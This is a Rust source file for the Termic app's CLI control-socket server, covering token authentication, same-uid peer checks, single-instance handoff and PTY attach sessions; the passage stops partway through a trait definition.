//! Production control-plane socket server for the `termic` CLI.
//!
//! Unix socket at `<data_dir>/termic.sock` (mode 0600), NDJSON framing
//! from `termic-proto`. Runs on its OWN thread, never the IPC/main
//! thread (docs/ipc.md: sync IO on the WKWebView event-loop thread froze
//! the Mac once already; the automation bridge's dedicated-thread model
//! is the template).
//!
//! Security model (docs/plans/cli.md, Security):
//! - The server ALWAYS binds; the unauthenticated surface is `hello`
//!   only (app-is-running + protocol version). That disclosure is the
//!   accepted price of the clear disabled-CLI error.
//! - Everything else requires BOTH the "Enable CLI" setting AND the
//!   per-boot token from `<data_dir>/cli-token` (0600, 244 random bits).
//! - The token lives ONLY in this module's state, NEVER in the app
//!   process environment: `pty_spawn` copies the full app env into every
//!   child, caged included, so an env-stashed token would hand a full
//!   sandbox escape to every agent.
//! - `getpeereid` (SO_PEERCRED on Linux) same-uid check on every
//!   connection, before a single byte is read.
//! - Caged agents get NO surface on this socket; the seatbelt profile
//!   carries a final socket deny + data-dir read deny (sandbox.rs). The
//!   one exception is a caged agent's OWN per-spawn socket ("caged
//!   callers" below), which exists only when the profile lets caged
//!   agents create tasks (cli_policy.rs).
//!
//! Webview RPC: work-state (working / waiting / done) exists only in the
//! webview, so `list`/`status` query it through a typed correlation-id
//! channel: emit `cli-rpc://request`, the frontend registry
//! (src/lib/cliRpc.ts, `window.__termic.rpc`) executes the handler and
//! replies via the `cli_rpc_result` command. This is NEW hardened code
//! that only borrows the debug bridge's correlation-id pattern; the
//! bridge itself (automation.rs, `/eval`) is never armed or reused here.

use std::collections::{HashMap, HashSet};
use std::io::BufReader;
use termic_proto::local::{Listener as LocalListener, Stream as LocalStream};
use std::path::{Path, PathBuf};
use std::sync::mpsc;
use std::sync::{Arc, Condvar, Mutex, OnceLock};
use std::time::{Duration, Instant};

use tauri::{Emitter, Manager};
use termic_proto as proto;
use termic_proto::{Command, ErrorCode, Reply, ReplyData, Request, StreamEvent, WaitOutcome, GROUP_COLORS};

use crate::cli_policy::{self, Caller, ForcedNew, SetupCage, SetupRun};
use crate::{dlog, Project, Task};

/// Darwin's sockaddr_un.sun_path is 104 bytes including the NUL.
#[cfg(unix)]
const MAX_SUN_PATH: usize = 103;

/// `open` is user-visible feedback; give a busy webview a little longer.
const OPEN_TIMEOUT: Duration = Duration::from_millis(10_000);
/// Simple read-modify webview RPCs (project add / remove w/o tasks).
const PROJECT_RPC_TIMEOUT: Duration = Duration::from_secs(60);
/// `new_task` covers worktree add + optional base fetch + mount; big
/// repos are slow. Setup streaming keeps the connection visibly alive.
const NEW_TASK_TIMEOUT: Duration = Duration::from_secs(180);
/// `archive_task` / `project_remove` run archive scripts + worktree
/// removal, per task for a project remove.
const ARCHIVE_TIMEOUT: Duration = Duration::from_secs(300);
/// `send_prompt` covers a tracked delivery into a running agent (~1s)
/// or a respawn (PTY spawn deadline 15s + margin); the injection into a
/// respawned agent continues app-side after the RPC returns.
const SEND_TIMEOUT: Duration = Duration::from_secs(60);
/// `close_tab` is a store mutation plus a durable-set rewrite: no process
/// spawn, no git, and the PTY is already stopped before it runs. Generous
/// only against a webview busy with a repaint.
const CLOSE_TAB_TIMEOUT: Duration = Duration::from_secs(10);
thread_local! {
    /// Set by the `quit` handler, consumed by `serve_conn` once the reply has
    /// been written: a flag rather than a direct call so teardown cannot race
    /// the reply it is supposed to follow.
    ///
    /// THREAD-LOCAL, not a global. `serve_listener` spawns one thread per
    /// connection and `handle_request` runs synchronously on it, so a global
    /// would let ANY concurrent connection consume the flag - a sibling
    /// `termic list` finishing its own write first would tear the app down
    /// before the quitting client's reply was flushed, which is the exact
    /// failure this mechanism exists to prevent, just moved from a timer race
    /// to a thread race. Thread-local also means a future caller of
    /// handle_request outside serve_conn cannot leave the flag armed for an
    /// unrelated request to trip over.
    static QUIT_AFTER_REPLY: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
    /// The same for `restart`.
    pub(crate) static RESTART_AFTER_REPLY: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Keepalive cadence on streamed replies (10s in production). Must stay
/// well under the CLI's 30s socket read timeout. Tests shrink every
/// watch-loop constant so the timing paths run in milliseconds.
pub(crate) const HEARTBEAT_EVERY: Duration = Duration::from_millis(if cfg!(test) { 50 } else { 10_000 });
/// Condvar wait slice while a delivery report is pending (reports do
/// not bump the cache seq, so this bounds their detection latency).
const CV_SLICE: Duration = Duration::from_millis(if cfg!(test) { 10 } else { 1000 });
/// How long a spawned prompt gets to confirm delivery (90s in
/// production): PTY spawn deadline (15s) + agent settle (6s) + generous
/// margin for a loaded machine. After this, the prompt counts as never
/// delivered.
const DELIVERY_TIMEOUT: Duration = Duration::from_millis(if cfg!(test) { 300 } else { 90_000 });
/// Grace for the webview's first agent-state push (app just launched)
/// and for a fresh task to appear in the pushed map. 15s in production.
const POPULATE_GRACE: Duration = Duration::from_millis(if cfg!(test) { 150 } else { 15_000 });
/// A cache older than this mid-wait means the webview stopped
/// reporting (reload that never came back, wedged UI): fail the wait
/// rather than trusting a frozen snapshot. 120s in production: the push
/// module re-pushes every 20s regardless of changes, and the wide
/// margin also rides out App Nap throttling of a fully idle, occluded
/// webview.
const CACHE_STALE_AFTER: Duration = Duration::from_millis(if cfg!(test) { 800 } else { 120_000 });
/// Own-prompt waits (30s in production): if the turn's "working" edge
/// was never observed (classifier miss) and the agent has sat idle this
/// long after confirmed delivery, call it settled. Heuristic honesty is
/// part of the contract (--help says "the agent stopped, not the work
/// is right"); hanging forever on a missed signal would be worse.
const IDLE_SETTLE_GRACE: Duration = Duration::from_millis(if cfg!(test) { 200 } else { 30_000 });

// ───────────────────────────── lifecycle ─────────────────────────────

/// Bind and serve. Called once from the app setup hook. Never panics the
/// app: every failure path logs and returns (the CLI then reports
/// "Termic did not start" / "not listening").
pub fn start(app: tauri::AppHandle) {
    std::thread::spawn(move || {
        // Before the socket, and on this thread rather than the main one:
        // it stats a handful of paths and may write one symlink. Runs
        // regardless of the "Enable CLI" setting, because a disabled CLI
        // keeps its command installed (it just refuses every request), and
        // a stale link is exactly as confusing either way.
        // Before reconcile, which only ever REPAIRS a link that already
        // exists. This is what creates the first one.
        auto_install_user_link();
        reconcile_link();
        server_main(app)
    });
}

/// Single instance per DATA DIR. If another termic already owns this data
/// dir's control socket, ask it to come to front and return true so the
/// caller exits before building a window. The data dir is the real unit:
/// the socket AND projects.json/tasks/ are single-writer per data dir, so
/// prod and beta (which share the release data dir) are mutually exclusive
/// by design, dev has its own (termic_dev), and e2e runs isolate via a
/// scratch TERMIC_DATA_DIR.
///
/// RELEASE only. Debug is newest-wins: relaunching `make dev` over a
/// lingering instance should hand the socket to the FRESH build (server_main
/// unlinks + rebinds), not defer to stale code.
///
/// `deep_link` (GH #192) is the `termic://` URL this process was launched
/// with, if any. It is handed to the surviving instance along with the
/// raise, so a link that spawned a fresh process still opens its New Task
/// dialog instead of dying with the process we are about to exit. macOS
/// routes links to the running app itself and never gets here; Windows and
/// Linux do spawn a second process, which is exactly this path.
pub fn another_instance_running(deep_link: Option<&str>) -> bool {
    // Read and cleared first, debug or not, so no child of ours inherits it.
    let relaunched = std::env::var_os(RELAUNCH_ENV).is_some();
    if relaunched {
        std::env::remove_var(RELAUNCH_ENV);
    }
    if cfg!(debug_assertions) {
        return false;
    }
    // A restart (the updater's relaunch) spawns us BEFORE the old process
    // has exited (tauri::process::restart spawns, then exits), and its
    // socket answers until it is gone. Deferring to it raises an instance
    // that is dying and leaves nothing running, which fits the report that
    // Linux needed a manual launch after every update. Wait for it to go.
    if relaunched {
        if let Ok(dir) = crate::global_dir() {
            wait_for_owner_to_exit(&dir.join(proto::SOCKET_FILE), Duration::from_secs(15));
        }
    }
    raise_owner(deep_link)
}

/// On a restart, stop being findable before the next process looks for us.
///
/// Unlinking the socket file makes every later connect fail, so the relaunched
/// process finds no owner no matter how long this one takes to exit (a GTK
/// teardown can outlast the 15s wait below, and then the new process deferred
/// to a dying one and quit). Our listener keeps its now-unreachable inode
/// until we are gone; the new process binds a fresh file.
pub fn release_socket_for_restart() {
    if let Ok(dir) = crate::global_dir() {
        release_socket_at(&dir.join(proto::SOCKET_FILE));
    }
}

fn release_socket_at(sock: &Path) {
    #[cfg(unix)]
    let _ = std::fs::remove_file(sock);
    #[cfg(not(unix))]
    let _ = sock;
}

/// Set by the exiting process when its exit is a restart, so the process it
/// spawns knows the instance holding the socket is on its way out.
pub const RELAUNCH_ENV: &str = "TERMIC_RELAUNCHED";

/// Until `sock` stops answering hello, or `limit` passes. One bounded wait at
/// boot, only after a restart; past the limit the normal single-instance
/// rule applies, so a predecessor that never exits still wins.
fn wait_for_owner_to_exit(sock: &Path, limit: Duration) {
    let until = std::time::Instant::now() + limit;
    while live_owner(sock).is_some() && std::time::Instant::now() < until {
        std::thread::sleep(Duration::from_millis(100));
    }
}

/// Hand a `termic://` URL (or a bare raise) to whichever instance owns
/// this data dir's socket, and report whether a LIVE one answered.
///
/// Split out of `another_instance_running` for the macOS deep-link
/// handoff: there the URL is not known until AFTER the single-instance
/// decision has been made and the raise already sent, because AppKit
/// delivers it as an Apple Event that only lands once the run loop turns
/// (see `handoff_deep_link_then_exit` in lib.rs). Unlike
/// `another_instance_running` this is NOT debug-gated: it is a plain
/// "forward to the owner", not a policy about whether we should exist.
pub fn raise_owner(deep_link: Option<&str>) -> bool {
    let Ok(dir) = crate::global_dir() else { return false };
    raise_existing(&dir.join(proto::SOCKET_FILE), deep_link)
}

/// Connect to `sock`; if a LIVE termic answers hello (not a stale socket
/// file left by a crash), ask it to raise its window (and take over any
/// deep link we were launched with) and report true.
fn raise_existing(sock: &Path, deep_link: Option<&str>) -> bool {
    let Some((mut writer, mut reader)) = live_owner(sock) else { return false };
    // Best-effort: bring the running instance to front, then let the caller
    // exit. If the raise is dropped, single-instance still holds; the user
    // just may need to click the running window. With a deep link, one
    // `open_url` does both (the server raises before queueing), so the URL
    // and the raise can never land out of order.
    let cmd = match deep_link {
        Some(url) => Command::OpenUrl { url: url.to_string() },
        None => Command::Raise,
    };
    let _ = proto::write_msg(&mut writer, &Request {
        id: "preflight".into(),
        token: None,
        profile: None,
        peer: None,
        from_task: None,
        cmd,
    });
    let _ = proto::read_msg::<_, Reply>(&mut reader);
    true
}

/// A connection to the live termic that owns `sock`, confirmed by a hello
/// reply (not a stale socket file left by a crash), or None.
fn live_owner(sock: &Path) -> Option<(proto::local::Stream, BufReader<proto::local::Stream>)> {
    let stream = proto::local::connect(sock).ok()?;
    let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(2)));
    let mut writer = stream.try_clone().ok()?;
    let mut reader = BufReader::new(stream);
    // Confirm a live instance via hello. A parseable hello reply (any
    // protocol) means a sibling is running and owns this data dir.
    let hello = Request {
        id: "preflight".into(),
        token: None,
        profile: None,
        peer: None,
        from_task: None,
        cmd: Command::Hello,
    };
    if proto::write_msg(&mut writer, &hello).is_err() {
        return None;
    }
    let alive = matches!(
        proto::read_msg::<_, Reply>(&mut reader),
        Ok(Some(reply)) if reply.ok && matches!(reply.data, Some(ReplyData::Hello(_)))
    );
    if !alive {
        return None;
    }
    Some((writer, reader))
}

fn server_main(app: tauri::AppHandle) {
    let dir = match crate::global_dir() {
        Ok(d) => d,
        Err(e) => {
            dlog(&format!("[cli] no data dir, control socket disabled: {e}"));
            return;
        }
    };
    let sock = dir.join(proto::SOCKET_FILE);
    #[cfg(unix)]
    if std::os::unix::ffi::OsStrExt::as_bytes(sock.as_os_str()).len() > MAX_SUN_PATH {
        dlog(&format!(
            "[cli] socket path exceeds the {MAX_SUN_PATH}-byte unix limit, control socket disabled: {}",
            sock.display()
        ));
        return;
    }
    // Stale socket from a previous boot (or a crashed instance): unlink
    // before bind, the standard unix-daemon dance.
    let _ = std::fs::remove_file(&sock);
    let listener = match proto::local::bind(&sock) {
        Ok(l) => l,
        Err(e) => {
            dlog(&format!("[cli] bind {} failed: {e}", sock.display()));
            return;
        }
    };
    #[cfg(unix)]
    if let Err(e) = std::fs::set_permissions(&sock, {
        use std::os::unix::fs::PermissionsExt;
        std::fs::Permissions::from_mode(0o600)
    }) {
        dlog(&format!("[cli] chmod 0600 on {} failed: {e}", sock.display()));
        return;
    }
    // Write the token only AFTER the socket is bound, so at startup the two
    // appear together (we never advertise a token before a live socket).
    // It is deliberately NOT removed on quit: a stale token then lingers
    // until the next launch overwrites it, which is harmless (useless
    // without a live server). On a write failure, unlink the socket we just
    // bound so nothing dangling is left either.
    let token = mint_token();
    if let Err(e) = write_token_file(&dir.join(proto::TOKEN_FILE), &token) {
        dlog(&format!("[cli] token file write failed, control socket disabled: {e}"));
        let _ = std::fs::remove_file(&sock);
        return;
    }
    dlog(&format!("[cli] listening on {}", sock.display()));
    let host: Arc<dyn CliHost> = Arc::new(TauriHost { app, token });
    // the per-spawn sockets of caged agents serve through the same host.
    let _ = CAGED_HOST.set(host.clone());
    serve_listener(listener, host);
}

/// Accept loop, decomposed from `server_main` so integration tests can
/// drive a real socket with a stub host.
fn serve_listener(listener: LocalListener, host: Arc<dyn CliHost>) {
    // A transient accept error (EMFILE when the app is fd-heavy with many
    // PTYs, ECONNABORTED, EINTR) must NOT kill the server thread: a dead
    // listener also silently breaks the release single-instance guard (a
    // second launch can't reach us, unlinks + rebinds, and two instances
    // race the shared projects.json/tasks/). Log and keep serving; give up
    // only if the listener is persistently broken.
    let mut consecutive_errors = 0u32;
    for stream in listener.incoming() {
        match stream {
            Ok(stream) => {
                consecutive_errors = 0;
                let host = host.clone();
                std::thread::spawn(move || serve_conn(stream, host));
            }
            Err(e) => {
                consecutive_errors += 1;
                dlog(&format!("[cli] accept failed ({consecutive_errors}): {e}"));
                if consecutive_errors > 64 {
                    dlog("[cli] too many consecutive accept failures, stopping control socket");
                    break;
                }
                // Brief backoff so a persistent condition (EMFILE) doesn't
                // spin this thread hot while file descriptors free up.
                std::thread::sleep(Duration::from_millis(100));
            }
        }
    }
}

fn serve_conn(stream: LocalStream, host: Arc<dyn CliHost>) {
    serve_conn_as(stream, host, &Caller::Full)
}

/// One connection, start to finish. A `Caged` caller arrived on its own
/// per-spawn socket, so every request goes through `handle_caged`: no token,
/// no attach, nothing past its allowlist.
fn serve_conn_as(stream: LocalStream, host: Arc<dyn CliHost>, caller: &Caller) {
    // Same-uid peer check BEFORE reading anything. Root is not exempted:
    // there is no reason for another uid, root included, to be here.
    if !peer_is_current_user(&stream) {
        return;
    }
    // A client that connects and never sends must not pin this thread.
    let _ = stream.set_read_timeout(Some(Duration::from_secs(30)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(10)));
    let mut writer = match stream.try_clone() {
        Ok(w) => w,
        Err(_) => return,
    };
    let mut reader = BufReader::new(stream);
    loop {
        let line = match proto::read_line(&mut reader) {
            Ok(Some(line)) => line,
            Ok(None) => return, // clean EOF
            Err(_) => return,   // timeout / oversized / mid-line EOF
        };
        let req = match serde_json::from_str::<Request>(&line) {
            Ok(req) => req,
            Err(e) => {
                let reply =
                    Reply::err("", ErrorCode::BadRequest, format!("malformed request: {e}"));
                if proto::write_msg(&mut writer, &reply).is_err() {
                    return;
                }
                continue;
            }
        };
        if let Caller::Caged { task_id } = caller {
            let reply = {
                let mut sink = SocketSink { writer: &mut writer };
                handle_caged(&req, task_id, &*host, &mut sink)
            };
            if proto::write_msg(&mut writer, &reply).is_err() {
                return;
            }
            continue;
        }
        // A live attach session takes over the WHOLE connection (frames
        // flow both ways); only a refused attach stays in the loop.
        if matches!(req.cmd, Command::Attach { .. }) && req.peer.is_some() {
            let reply = Reply::err(&req.id, ErrorCode::Unsupported, "attach does not reach across machines");
            if proto::write_msg(&mut writer, &reply).is_err() {
                return;
            }
            continue;
        }
        if matches!(req.cmd, Command::Attach { .. }) {
            match validate_attach(&req, &*host) {
                Err(reply) => {
                    if proto::write_msg(&mut writer, &*reply).is_err() {
                        return;
                    }
                    continue;
                }
                Ok((task_id, attachment)) => {
                    run_attach_session(&req.id, task_id, attachment, host, reader, writer);
                    return;
                }
            }
        }
        let reply = {
            let mut sink = SocketSink { writer: &mut writer };
            handle_request(&req, &*host, &mut sink)
        };
        let wrote = proto::write_msg(&mut writer, &reply).is_ok();
        // `quit` defers teardown to HERE, once the reply is actually on the
        // wire. Exiting from inside handle_request raced the write: on a busy
        // machine (this app exists to run many agents) the serving thread can
        // be descheduled past any fixed grace, the socket closes first, and a
        // SUCCESSFUL quit is reported to the client as CONNECTION_LOST. Once
        // write_msg returns the bytes are buffered in the kernel and survive
        // our exit.
        // Deliberately NOT gated on `wrote`: the commit was received and
        // processed, so a client that died before reading its reply does not
        // cancel a quit the user asked for. Only the ORDER is guaranteed here,
        // not delivery.
        if QUIT_AFTER_REPLY.with(|f| f.replace(false)) {
            host.quit_app();
        }
        if RESTART_AFTER_REPLY.with(|f| f.replace(false)) {
            host.restart_app();
        }
        if !wrote {
            return;
        }
    }
}

// ───────────────────────────── attach ────────────────────────────────

/// Resolve + subscribe the attach target; every failure is an ordinary
/// error Reply (boxed: clippy's result_large_err) and the connection
/// stays in the request/reply loop.
fn validate_attach(
    req: &Request,
    host: &dyn CliHost,
) -> Result<(String, crate::PtyAttachment), Box<Reply>> {
    let Command::Attach { task, project, shell, tab, cwd } = &req.cmd else {
        unreachable!("validate_attach called with a non-attach command")
    };
    if let Some(refused) = auth_gate(req, host) {
        return Err(Box::new(refused));
    }
    if *shell && tab.is_some() {
        return Err(Box::new(Reply::err(
            &req.id,
            ErrorCode::BadRequest,
            "--shell targets the aux terminal, which is not a strip tab; drop one of the flags",
        )));
    }
    let (projects, tasks) = host.projects_tasks();
    let t = resolve_task_arg(&projects, &tasks, task.as_deref(), project.as_deref(), cwd.as_deref())
        .map_err(|e| Box::new(Reply { id: req.id.clone(), ok: false, data: None, error: Some(e) }))?;
    let pty = match tab.as_deref() {
        // `--tab`: the selector resolves to a tab id, and the id to that
        // tab's own live agent PTY, never a fallback to a sibling.
        Some(sel) => {
            let rt = resolve_tab_selector(host, t, sel).map_err(|e| {
                Box::new(Reply { id: req.id.clone(), ok: false, data: None, error: Some(e) })
            })?;
            host.find_tab_pty(&t.id, &rt.id)
                .map_err(|e| Box::new(Reply::err(&req.id, ErrorCode::Unsupported, e)))?
        }
        None => {
            let kind = if *shell { "aux" } else { "agent" };
            host.find_role_pty(&t.id, kind)
                .map_err(|e| Box::new(Reply::err(&req.id, ErrorCode::Unsupported, e)))?
        }
    };
    let attachment = host
        .pty_subscribe(&pty)
        .map_err(|e| Box::new(Reply::err(&req.id, ErrorCode::Unsupported, e)))?;
    Ok((t.id.clone(), attachment))
}

/// The live attach session: PTY output frames out, keystroke/resize
/// frames in, until one side ends it. The client's input is read on its
/// own thread (a blocked socket read is only interruptible by shutdown);
/// PTY output is forwarded on this thread, parked in recv() with no
/// timer: every end condition arrives IN-BAND on the tap channel (the
/// input thread posts the client's detach through its sender clone, the
/// PTY reader posts "exited" at EOF, archive posts its reason).
fn run_attach_session(
    req_id: &str,
    task_id: String,
    attachment: crate::PtyAttachment,
    host: Arc<dyn CliHost>,
    reader: BufReader<LocalStream>,
    mut writer: LocalStream,
) {
    // Both directions can be legitimately silent for minutes; EOF is
    // the liveness signal, not a read timeout. (The socket options live
    // on the shared file description, so this covers the reader too.)
    let _ = writer.set_read_timeout(None);

    // `ready` tells the client to enter raw mode; the backlog replays
    // the retained screen state so an idle TUI is not a blank window.
    if proto::write_msg(&mut writer, &proto::AttachFrame::ready()).is_err() {
        return;
    }
    if !attachment.backlog.is_empty()
        && proto::write_msg(&mut writer, &proto::AttachFrame::out(&attachment.backlog)).is_err()
    {
        return;
    }

    // Input thread: client frames -> PTY. Every exit (a detach frame,
    // client EOF, our shutdown below) posts an in-band detach so the
    // forwarder wakes; the blocking send is bounded by the forwarder's
    // own 10s socket write timeout in the worst (stalled-client) case.
    let input_thread = {
        let host = host.clone();
        let detach_tx = attachment.tx.clone();
        let pty_id = attachment.pty_id.clone();
        let mut reader = reader;
        std::thread::spawn(move || {
            while let Ok(Some(line)) = proto::read_line(&mut reader) {
                let Ok(frame) = serde_json::from_str::<proto::AttachFrame>(&line) else {
                    continue;
                };
                match frame.kind.as_str() {
                    "in" => {
                        if let Some(bytes) = frame.data_bytes() {
                            let _ = host.pty_input(&pty_id, &bytes);
                        }
                    }
                    "resize" => {
                        if let (Some(rows), Some(cols)) = (frame.rows, frame.cols) {
                            let _ = host.pty_set_size(&pty_id, rows, cols, Some(("cli", "termic attach")));
                        }
                    }
                    "detach" => break,
                    // Unknown kinds are skipped (additive contract).
                    _ => {}
                }
            }
            let _ = detach_tx.send(crate::PtyTapMsg::Detach("detached".into()));
        })
    };

    // Output forwarder: tap -> socket. Disconnect is a rare backstop
    // now (both senders gone); with the explicit exited notice in
    // place, its usual cause is a tap force-dropped for falling behind.
    let reason = loop {
        match attachment.rx.recv() {
            // Empty: a resize nudge (PtyFeed::nudge), not output.
            Ok(crate::PtyTapMsg::Data(bytes)) if bytes.is_empty() => {}
            Ok(crate::PtyTapMsg::Data(bytes)) => {
                if proto::write_msg(&mut writer, &proto::AttachFrame::out(&bytes)).is_err() {
                    // Client socket gone; the input thread sees EOF too.
                    break "detached".to_string();
                }
            }
            Ok(crate::PtyTapMsg::Detach(reason)) => break reason,
            Err(std::sync::mpsc::RecvError) => break "lagged".to_string(),
        }
    };

    // Best-effort epilogue: the in-band reason, then the final Reply
    // that ends the session protocol. On a dead socket both just fail.
    if reason != "detached" {
        let _ = proto::write_msg(&mut writer, &proto::AttachFrame::detach(&reason));
    }
    let _ = proto::write_msg(
        &mut writer,
        &Reply::ok(req_id, ReplyData::Attach(proto::AttachData { task_id, reason })),
    );
    // Unblock the input thread's socket read so it can exit.
    let _ = writer.shutdown(std::net::Shutdown::Both);
    let _ = input_thread.join();
}

// ───────────────────────────── dispatch ──────────────────────────────

/// Where streamed events go on their way to the client. The socket
/// writer in production; a Vec in tests. An Err from `emit` means the
/// client is gone: streaming verbs abort their watch instead of
/// blocking a dead connection's thread forever.
pub(crate) trait EventSink {
    fn emit(&mut self, ev: &StreamEvent) -> std::io::Result<()>;
}

struct SocketSink<'a> {
    writer: &'a mut LocalStream,
}

impl EventSink for SocketSink<'_> {
    fn emit(&mut self, ev: &StreamEvent) -> std::io::Result<()> {
        proto::write_msg(self.writer, ev)
    }
}

/// One registered agent CLI, as the verbs need it: enough to validate
/// `--agent` and refuse `wait` on an agent with no settle signal.
#[derive(Debug, Clone)]
pub(crate) struct AgentMeta {
    pub id: String,
    /// "agent" or "terminal" (terminal entries have no work-done
    /// machinery at all).
    pub kind: String,
    pub work_done: bool,
    pub disabled: bool,
    /// Registry `resume_id_args` non-empty: the agent can resume a
    /// SPECIFIC session by id, the `--resume <SESSION_ID>` gate (GH #169).
    pub id_resume: bool,
    /// Named accounts (GH #278), the `--account` gate.
    pub accounts: Vec<String>,
    /// Display labels by account name; `--account` takes either.
    pub account_labels: std::collections::HashMap<String, String>,
}

impl AgentMeta {
    /// The account `--account <n>` means: by name, else by label, either
    /// case-insensitively. Always returns the NAME, which is the store.
    fn account_named(&self, n: &str) -> Option<&String> {
        self.accounts.iter().find(|a| a.eq_ignore_ascii_case(n)).or_else(|| {
            self.accounts.iter().find(|a| self.account_labels.get(*a).is_some_and(|l| l.eq_ignore_ascii_case(n)))
        })
    }
}

/// Everything the request handler needs from the app, behind a trait so
/// the dispatch + resolution logic is testable without a running Tauri.
pub(crate) trait CliHost: Send + Sync {
    fn cli_enabled(&self) -> bool;
    fn token(&self) -> &str;
    fn app_version(&self) -> String;
    fn projects_tasks(&self) -> (Vec<Project>, Vec<Task>);
    /// Per-task agent state for `list`/`status` rows. Since Phase 1
    /// this reads the webview-pushed cache, not a webview round-trip.
    /// `None` = the webview has never pushed (still booting); per-task
    /// entries may still be missing.
    fn work_states(&self, ids: &[String]) -> Option<HashMap<String, WorkStateInfo>>;
    fn open_task_in_ui(&self, task_id: &str) -> Result<(), String>;
    fn raise_window(&self);
    /// Queue a `termic://` URL for the webview (GH #192). Only the
    /// single-instance handoff calls this; the in-process deep-link
    /// callback queues directly. Default no-op so test hosts, which never
    /// exercise the handoff, don't each need a stub.
    fn deliver_deep_link(&self, _url: &str) {}
    /// (tasks with live agents, live agent PTYs). Ground truth from the
    /// PTY map, not the webview cache.
    fn live_agent_counts(&self) -> (u32, u32);
    /// Tear the app down. Everything the app owns dies with it.
    fn quit_app(&self);
    fn diff_stat(&self, task: &Task) -> Option<proto::DiffStat>;
    /// Registered agent CLIs (Settings registry).
    fn agents(&self) -> Vec<AgentMeta>;
    /// Typed webview RPC, no progress.
    fn rpc(
        &self,
        method: &str,
        params: serde_json::Value,
        timeout: Duration,
    ) -> Result<serde_json::Value, String>;
    /// Typed webview RPC with a progress callback (setup output
    /// streaming; idle ticks drive keepalive heartbeats).
    fn rpc_stream(
        &self,
        method: &str,
        params: serde_json::Value,
        timeout: Duration,
        on_progress: &mut dyn FnMut(RpcProgress),
    ) -> Result<serde_json::Value, String>;
    /// The webview-pushed agent-state cache `wait` blocks on.
    fn agent_cache(&self) -> &AgentCache;
    /// Delivery confirmations for CLI-injected prompts.
    fn prompt_reports(&self) -> &PromptReports;
    /// Stop every live PTY of a task and guarantee it is gone: SIGTERM,
    /// a short grace, then SIGKILL the remainder. Returns the victim count.
    /// The grace exists so an agent can flush its session transcript; the
    /// SIGKILL sweep is what archive's worktree removal relies on.
    fn kill_task_ptys(&self, task_id: &str) -> u32;
    /// `git rev-parse --show-toplevel` for `new` run outside any
    /// registered project: is the cwd a repo we could register?
    fn git_toplevel(&self, cwd: &str) -> Option<String>;
    /// Every working-tree path of the repo containing `path` (the
    /// `git worktree list` set, main checkout first), for `new --from`
    /// project resolution. Empty = not a git worktree. `git_toplevel`
    /// cannot serve here (it answers the WORKTREE root), and deriving the
    /// main root from git-common-dir breaks on bare-repo hubs, submodules
    /// and --separate-git-dir clones; the worktree list is layout-proof.
    fn repo_worktrees(&self, _path: &str) -> Vec<String> {
        Vec::new()
    }
    /// The send-to-main flow (`apply`), typed so the verb can pin
    /// distinct exit codes on the failure classes.
    fn apply_diff(&self, task_id: &str) -> Result<crate::SendDiffResult, crate::SendDiffError>;
    /// Full diff summary vs the base branch (`task_diff`'s engine).
    fn diff_summary(&self, task_id: &str) -> Result<crate::TaskDiffSummary, String>;
    /// Resolve the PTY `attach`/`logs` target: kind is "agent" or "aux".
    fn find_role_pty(&self, task_id: &str, kind: &str) -> Result<String, String>;
    /// Resolve ONE tab's live agent PTY by its stable tab id (`--tab`,
    /// GH #138 part 2). Err covers dead agent tabs and shell/terminal
    /// tabs, which never carry a role (write-only from the CLI).
    fn find_tab_pty(&self, task_id: &str, tab_id: &str) -> Result<String, String>;
    /// The retained output tail of a role-tagged PTY.
    fn pty_logs(&self, pty_id: &str, max: usize) -> Result<(Vec<u8>, bool), String>;
    /// Register a live attach tap + backlog snapshot on a PTY.
    fn pty_subscribe(&self, pty_id: &str) -> Result<crate::PtyAttachment, String>;
    /// Type bytes into a PTY (the attach `in` path).
    fn pty_input(&self, pty_id: &str, data: &[u8]) -> Result<(), String>;
    /// The process a PTY started (its root), for a phone's call to take
    /// Claude Code's voice from it. None where there is none to name.
    fn pty_pid(&self, _pty_id: &str) -> Option<u32> {
        None
    }
    /// A remote client (phone, other computer) interrupted this PTY. Its
    /// key bypassed the window's keyboard, so the window is told, and ends
    /// the turn as it would for a watched Escape (lib/remoteInterrupt.ts).
    fn note_remote_interrupt(&self, _task_id: &str, _pty_id: &str) {}
    /// A phone or another computer answered the question on this PTY's
    /// screen. Those keys bypassed the window, whose typing is what clears a
    /// tab's "Needs you"; after a deny the agent never works again to clear it.
    fn note_remote_answer(&self, _task_id: &str, _pty_id: &str) {}
    /// A PTY's current size as (rows, cols): what a remote terminal view
    /// draws at (the host owns the size; docs/remote.md). None when gone.
    fn pty_size(&self, _pty_id: &str) -> Option<(u16, u16)> {
        None
    }
    /// Resize a PTY (the attach `resize` path, opt-in client-side). `by` is
    /// the screen that took the size, `(kind, name)` with kind "phone",
    /// "computer" or "cli", shown on the pane it took it from; None for a
    /// size handed back.
    fn pty_set_size(&self, pty_id: &str, rows: u16, cols: u16, by: Option<(&str, &str)>) -> Result<(), String>;
    /// Put a PNG on this computer's clipboard (a paired computer's paste).
    fn set_clipboard_image(&self, _png: &[u8]) -> Result<(), String> {
        Err("this host has no clipboard".into())
    }
    /// Save a pasted image where agents read pasted images; its path.
    fn save_pasted_image(&self, _png: &[u8]) -> Result<String, String> {
        Err("this host cannot save images".into())
    }
    /// Tell live attach sessions on this task why they are ending,
    /// BEFORE the PTYs are killed.
    fn notify_detach(&self, task_id: &str, reason: &str);
    /// The same, narrowed to ONE tab (`tab close`): the task's other
    /// agents keep running, so their attach sessions must not be told
    /// anything.
    fn notify_tab_detach(&self, task_id: &str, tab_id: &str, reason: &str);
    /// Stop one tab's agent PTY and guarantee it is gone: SIGTERM, a
    /// short grace, then SIGKILL. Returns the victim count. Called AFTER
    /// the webview drops the tab, as the termination guarantee over its
    /// fire-and-forget kill; see `crate::stop_tab_ptys` for why running
    /// it first is the wrong order.
    fn stop_tab_ptys(&self, task_id: &str, tab_id: &str) -> u32;
    /// The user's home directory (session transcripts live under it).
    fn home_dir(&self) -> Option<PathBuf>;
    /// The built-in a task's agent runs (a clone's base, else its id) and
    /// the config dir its Settings env relocates it to
    /// (`CLAUDE_CONFIG_DIR=...`, inherited by a clone that sets no env of
    /// its own), from the task's own profile. None keeps the default.
    fn agent_base_and_dir(&self, t: &Task) -> (String, Option<PathBuf>) {
        (t.cli.clone(), None)
    }
    /// The registered agent CLIs of ONE profile. A caged caller validates
    /// against its own profile's registry, never the root's.
